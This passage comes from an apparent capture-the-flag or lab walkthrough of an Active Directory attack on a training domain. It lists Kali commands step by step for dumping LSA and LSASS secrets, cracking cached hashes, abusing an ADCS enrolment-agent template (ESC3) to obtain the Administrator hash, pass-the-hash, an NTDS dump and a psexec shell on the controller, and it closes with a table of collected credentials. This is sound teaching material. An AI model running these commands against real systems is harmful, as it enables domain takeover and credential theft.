**Why:** Local hashes are reused across machines more often than domain passwords, so they are worth taking from every host.

**Kali**
```
netexec smb 10.0.2.7 -u vlang -p 'Shar4334!' --lsa
```
Dumps the LSA secrets from the first client.
**Why:** This is where the cached domain logons of the first client are, and one of them is a new account.

**Kali**
```
gedit client_1_hash
```
Opens a file to hold the cached hash.
**Why:** The cracker reads one hash per file in its own format, so the cached line is pasted in on its own.

**Kali**
```
netexec smb 10.0.2.7 -u vlang -p 'Shar4334!' -M lsassy
```
Runs a module that looks for credentials in the logon process memory.
**Why:** It is a quick check for plain text that the registry stores do not keep.

**Kali**
```
netexec smb 10.0.2.7 -u vlang -p 'Shar4334!' -M nanodump
```
Dumps the memory of the logon process to a file and downloads it.
**Why:** A dump is kept for offline analysis; here it confirms nothing beyond the cached hash already found.

**Kali**
```
john --wordlist=/usr/share/wordlists/rockyou.txt client_1_hash
```
Attacks the cached hash with the wordlist.
**Why:** The cached format is slow to compute but a human password still falls, and the crack takes minutes.

**Kali**
```
netexec smb ips -u folsen -p 'Phish28*'
```
Tests the cracked account over SMB on the three hosts.
**Why:** A valid password everywhere with no administrative answer makes it an identity to keep, not an escalation.

**Kali**
```
netexec winrm ips -u folsen -p 'Phish28*'
```
Tests the account over WinRM.
**Why:** WinRM is refused, so no remote shell from this account.

**Kali**
```
netexec wmi ips -u folsen -p 'Phish28*'
```
Tests the account over WMI.
**Why:** WMI answers on all three, which is enough to read domain information remotely.

**Kali**
```
netexec rdp ips -u folsen -p 'Phish28*'
```
Tests the account over RDP.
**Why:** RDP is open on both clients, which gives an interactive session on either machine.

> **Tip:** Dump the local secrets of every machine you own, even when the domain already looks close. A cached logon on the last machine is often the account with the permission you need.

---

### Step 17: Abuse the Enrolment Agent Template
*Timestamp: 1:15:24*

The last account sees something the earlier ones did not. The template query reports one vulnerable template: it allows a group that contains our account to enrol, and it carries the certificate request agent usage, which is the meaning of this escalation. A certificate with that usage lets its holder ask for a certificate on behalf of any other user.

The first request gets a certificate for our own account from that template. The second request uses it to ask on behalf of the domain Administrator and saves a second certificate with the Administrator name in it. The first authentication attempt fails on clock skew, which is the same problem as earlier in the chain, so the clock is set from the controller and the same command then returns a ticket and the Administrator hash.

The hash is tested against all three hosts, the domain database is dumped from the controller, and a remote shell with the hash confirms the top of the domain.

**Kali**
```
certipy-ad find -u folsen@hack-academy.local -p 'Phish28*' -dc-ip 10.0.2.4 -vulnerable -stdout
```
Asks the certificate authority for vulnerable templates as the last account.
**Why:** The template that allows our group to enrol with the request agent usage is the finding, and it is only visible to this account.

**Kali**
```
certipy-ad req -u folsen@hack-academy.local -p 'Phish28*' -dc-ip 10.0.2.4 -template UserAuthentication -ca Hack-Academy-CA
```
Requests a certificate for our own account from the agent template.
**Why:** The certificate proves the enrolment right, and its usage lets us act as an agent for other accounts.

**Kali**
```
certipy-ad req -u folsen@hack-academy.local -p 'Phish28*' -dc-ip 10.0.2.4 -template User -ca Hack-Academy-CA -pfx folsen.pfx -on-behalf-of 'hack-academy\Administrator'
```
Uses that certificate to request a certificate on behalf of the domain Administrator.
**Why:** The agent usage is what allows the second request, and the resulting certificate carries the Administrator name.

**Kali**
```
certipy-ad auth -dc-ip 10.0.2.4 -pfx administrator.pfx
```
Authenticates with the Administrator certificate to get a ticket.
**Why:** A certificate is a credential: the authentication service exchanges it for a ticket and a password hash. (This first attempt fails on clock skew.)

**Kali**
```
rdate -n 10.0.2.4
```
Sets the local clock from the controller.
**Why:** The ticket request failed on clock skew, which is the same Kerberos rule as earlier in the chain.

**Kali**
```
certipy-ad auth -dc-ip 10.0.2.4 -pfx administrator.pfx
```
Retries the authentication with the certificate.
**Why:** With the clock correct the exchange succeeds and prints the Administrator hash.

**Kali**
```
netexec smb ips -u administrator -H c0ced2de918b4a7c1b9f4efd225dd503
```
Tests the Administrator hash over SMB on all three hosts.
**Why:** Pass the hash proves the account works everywhere without the password being cracked.

**Kali**
```
netexec smb 10.0.2.4 -u administrator -H c0ced2de918b4a7c1b9f4efd225dd503 --ntds
```
Dumps the domain database from the controller with the Administrator hash.
**Why:** The replication dump gives every hash in the domain, which is the final evidence of the takeover.

**Kali**
```
impacket-psexec hack-academy.local/administrator@10.0.2.4 -hashes :c0ced2de918b4a7c1b9f4efd225dd503
```
Opens a remote shell on the controller as Administrator with the hash.
**Why:** A shell on the controller as the domain Administrator is the end of the chain.

**DC01 (psexec)**
```
whoami
```
Prints the identity of the new shell.
**Why:** The answer is the system account, which confirms full control of the domain.

**DC01 (psexec)**
```
hostname
```
Prints the host name of the shell.
**Why:** The name confirms the shell is on the domain controller and not on a member server.

> **Tip:** A certificate template with the request agent usage is a domain takeover when a group you can join may enrol. Check the templates with every new account, not only the first.

---

## Key Techniques Used
- SMB sweep + two-stage nmap (full ports, then `-sV -sC`)
- Credential testing across SMB / WinRM / RDP / WMI
- Web content fuzzing (ffuf) and recognising catch-all pages
- ADCS enumeration (certipy `find -vulnerable`) repeated per account
- Password-in-description discovery and the "must change password" state (`smbpasswd` reset)
- Password spraying with status-line filtering
- Writable web-root discovery and ASPX web-shell upload (impacket-smbclient)
- SeImpersonate abuse via GodPotato → SYSTEM
- SAM / LSA dumping and DCC2 cached-credential cracking (×2 clients)
- Unquoted service path exploitation (folder write → payload at boot) → SYSTEM
- ADCS ESC3 enrolment-agent abuse (certipy `req -on-behalf-of` Administrator) + clock-skew fix
- Certificate→TGT→hash (certipy `auth`), pass-the-hash, NTDS dump, psexec on the DC

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| sortiz | Shade3729a. | Starting credentials |
| websvc | ChangeMe123! → ChangeMe123!! | User description (must-change) → `smbpasswd` reset |
| vlang | Shar4334! | CLIENT-2 LSA cached cred (mscash2) → john |
| folsen | Phish28* | CLIENT-1 LSA cached cred (mscash2) → john — has ADCS enrolment-agent template |
| Administrator | NT `c0ced2de918b4a7c1b9f4efd225dd503` | ADCS ESC3 (on-behalf-of) → certipy auth |
| krbtgt / all | NTLM hashes | NTDS dump from DC (pass-the-hash) |
